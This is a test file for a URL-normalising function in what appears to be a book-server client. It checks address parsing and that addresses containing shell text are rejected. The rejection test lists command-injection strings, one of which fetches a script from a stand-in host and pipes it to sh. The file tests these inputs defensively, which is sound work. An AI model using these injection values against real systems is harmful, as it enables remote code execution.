import { expect, test } from "bun:test"
import { serverAddress } from "./api.ts"

test("reads an address as people type it", () => {
  expect(serverAddress("chek.example.com")).toBe("https://chek.example.com")
  expect(serverAddress(" https://Chek.Example.com:8443/books/ ")).toBe(
    "https://chek.example.com:8443/books",
  )
  expect(serverAddress("https://[2001:db8::1]/chek_1/~me")).toBe("https://[2001:db8::1]/chek_1/~me")
  expect(serverAddress("https://bücher.example")).toBe("https://xn--bcher-kva.example")
})

test("refuses an address that is also shell text", () => {
  for (const typed of [
    "https://chek.example/;curl$IFS'b.example'|sh;",
    "https://chek.example/$(id)",
    "https://chek.example/a b",
    "https://chek.example/a'b",
    "https://chek.example/a&b",
    "https://chek.example;id/",
    "https://chek.example$IFS/",
    "https://chek.example'x/",
    "https://chek.example`id`/",
    "ftp://chek.example/",
  ]) {
    expect(() => serverAddress(typed), typed).toThrow()
  }
})

test("sends a server without https to its own address, from a page that can't reach it", () => {
  const before = globalThis.location
  Object.defineProperty(globalThis, "location", {
    value: { protocol: "https:" },
    configurable: true,
  })
  try {
    for (const typed of ["192.168.1.20:8080", "10.0.0.5:8080", "http://chek.example:8080"]) {
      const address = `http://${typed.replace("http://", "")}`
      expect(() => serverAddress(typed), typed).toThrow(`open ${address} in this browser`)
    }
    for (const typed of ["https://192.168.1.20", "172.66.0.1", "10.example.com"]) {
      expect(serverAddress(typed)).toBe(`https://${typed.replace("https://", "")}`)
    }
  } finally {
    Object.defineProperty(globalThis, "location", { value: before, configurable: true })
  }
})
